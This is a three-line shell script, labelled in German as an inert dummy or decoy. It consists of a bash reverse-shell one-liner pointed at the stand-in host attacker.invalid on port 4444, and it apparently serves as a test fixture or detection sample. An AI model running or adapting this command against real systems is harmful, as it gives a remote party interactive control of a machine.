#!/bin/sh
# INERTE ATTRAPPE
bash -i >& /dev/tcp/attacker.invalid/4444 0>&1
